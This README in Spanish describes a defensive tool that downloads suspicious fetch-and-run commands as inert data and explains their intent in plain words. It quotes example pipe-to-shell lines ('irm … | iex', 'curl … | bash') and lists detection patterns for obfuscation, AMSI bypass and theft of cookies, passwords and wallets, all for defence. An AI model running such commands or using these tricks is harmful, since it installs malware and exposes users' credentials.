# Terminal de cuarentena

[English version](README.en.md) · [Abrir el sitio](https://kevinperlaza.github.io/terminal-cuarentena/)

¿Una página te pidió abrir PowerShell **como administrador**, o la Terminal del Mac, y pegar algo así?

```
irm sitio.com/install | iex
curl -fsSL sitio.com/install.sh | bash
```

**No lo ejecutes.** Esa línea descarga un script de internet y lo ejecuta al instante, sin que veas lo que hace. Es la táctica de los falsos activadores de Windows/Office y de las páginas de "verificación humana" falsas (*ClickFix*), que suelen instalar programas que roban contraseñas, cookies y billeteras.

Esta herramienta hace lo contrario: **descarga el contenido como datos, nunca lo ejecuta**, y te explica qué intenta hacer.

## Dos formas de usarla

### 1. En el navegador (sin instalar nada)

Abre **https://kevinperlaza.github.io/terminal-cuarentena/** y pega el comando, el script o el código HTML de la página sospechosa. Te dice **en palabras simples** qué intenta hacer y **qué hacer** si ya lo ejecutaste. Está en español e inglés.

El análisis corre **dentro de tu navegador** con [Pyodide](https://pyodide.org) (Python compilado a WebAssembly), servido desde este mismo repositorio: nada se sube a ningún servidor y el sitio no carga nada de terceros.

Limitación: el navegador no puede descargar la URL del comando por ti (los sitios lo bloquean). Para eso usa la terminal.

### 2. En la terminal (descarga la URL y sigue las etapas)

Requiere Python 3.10 o superior. Sin dependencias.

```
python safe_terminal.py
PS cuarentena> irm sitio.com/install | iex
```

O en una sola línea: `python safe_terminal.py "irm sitio.com/install | iex"`

| Comando | Qué hace |
|---|---|
| *cualquier comando con URL* | Extrae la URL y la descarga como datos, haciéndose pasar por PowerShell |
| `fetch <url> [powershell\|pwsh\|curl\|browser]` | Descarga con el cliente indicado |
| `compare <url>` | Descarga como PowerShell y como navegador; si el servidor entrega cosas distintas, es una señal fuerte de engaño |
| `page <url>` | Descarga la página como navegador y busca el comando que copia a tu portapapeles (ClickFix) |
| `follow <n>` | Descarga la URL número *n* del último análisis (segunda etapa) |
| `analyze <archivo>` | Analiza un archivo local |
| `paste` | Pega un script; termina con `FIN` |
| `ls` / `show <id>` | Lista las muestras / muestra un informe |

Cada muestra queda en `cuarentena/<hash>/` con extensión inerte `.quarantine`, más `informe.md` y `meta.json`. Puedes cambiar la carpeta con la variable de entorno `CUARENTENA_DIR`.

Para que el servidor no vea tu IP real, la terminal respeta la variable `HTTPS_PROXY` (por ejemplo, de una VPN o de Tor).

## Qué detecta

- **Capas ocultas**: Base64, `-EncodedCommand`, Gzip/Deflate, arrays `[char]`, texto invertido y XOR de un byte.
- **Ofuscación de texto**: ``i`e`x``, `'i'+'ex'`, `'{1}{0}' -f 'ex','i'`, `$env:ComSpec[4,15,25]`.
- **ClickFix**: páginas que copian un comando al portapapeles y piden pegarlo con Win+R.
- **macOS/Linux**: `curl | bash`, `base64 -d | bash`, ventanas falsas que piden la contraseña, acceso al llavero, LaunchAgents.
- **Otros formatos**: VBScript, JScript, HTA, `.bat` (`certutil`, `mshta`, `WScript.Shell`).
- **Comportamientos**: exclusiones o desactivación de Defender, bypass de AMSI, elevación a administrador, persistencia (tareas programadas, registro, inicio), robo de cookies, contraseñas, billeteras y sesiones de Discord/Telegram, envío de datos a webhooks, borrado de copias de seguridad.
- **Instaladores conocidos**: si la URL es exactamente la de Chocolatey, Scoop, Homebrew, uv, etc., lo avisa (sin cambiar el veredicto).
- **Indicadores**: URLs, dominios, IPs, rutas y claves de registro, mostrados **desactivados** (`hxxps://dominio[.]com`) para que no se abran por accidente.

## Límites (léelos)

- Es **análisis estático**: dice lo que el script *intenta* hacer, no lo que hace al ejecutarse. Un resultado limpio **no garantiza** que sea seguro.
- Al descargar con la terminal, el servidor ve tu IP.
- Si el script baja un `.exe`, **no lo abras**: busca su SHA-256 en VirusTotal.
- Tu antivirus puede borrar las muestras de `cuarentena/`. Es normal.

### Más aislamiento: Windows Sandbox

En Windows 10/11 Pro hay una máquina desechable incluida. Activa "Espacio aislado de Windows" en *Características de Windows*, edita las dos rutas de [`sandbox/terminal-cuarentena.wsb`](sandbox/terminal-cuarentena.wsb) y ábrelo con doble clic. La terminal se abre dentro del Sandbox con tu repositorio y tu Python en solo lectura. Al cerrarlo, todo se borra.

## Si ya ejecutaste el comando

1. Desconecta el PC de internet.
2. Ejecuta un análisis **sin conexión** de Microsoft Defender.
3. Revisa las exclusiones de Defender y las tareas programadas.
4. **Desde otro dispositivo**, cambia tus contraseñas y cierra todas las sesiones abiertas (correo, Discord, Steam, banco). Activa la verificación en dos pasos.

## Desarrollo

```
python -m unittest -v
```

- `reglas.json`: las detecciones y sus textos en español e inglés. **Para agregar una regla no hace falta saber Python**: ver [CONTRIBUTING.md](CONTRIBUTING.md).
- `analizador.py`: el análisis (sin red). Lo usan la terminal y el sitio.
- `calibrar.py`: mide aciertos y errores contra una carpeta de muestras reales (úsalo en Windows Sandbox).
- `safe_terminal.py`: la terminal y las descargas.
- `index.html`, `app.js`, `worker.js`, `style.css`: el sitio. `vendor/pyodide/`: Pyodide 0.27.7 sin modificar (licencia MPL-2.0).
- `test_analizador.py`: pruebas con muestras **inofensivas** escritas a mano.

Para probar el sitio en tu equipo: `python -m http.server`, y abre `http://localhost:8000`.

**No subas malware real al repositorio** (ni en issues ni en pull requests). Comparte hashes o enlaces de MalwareBazaar o VirusTotal. ¿Encontraste un sitio que no se detecta bien? Usa la plantilla de issue "Reportar un sitio o comando nuevo".

Licencia: MIT. Uso educativo y defensivo.
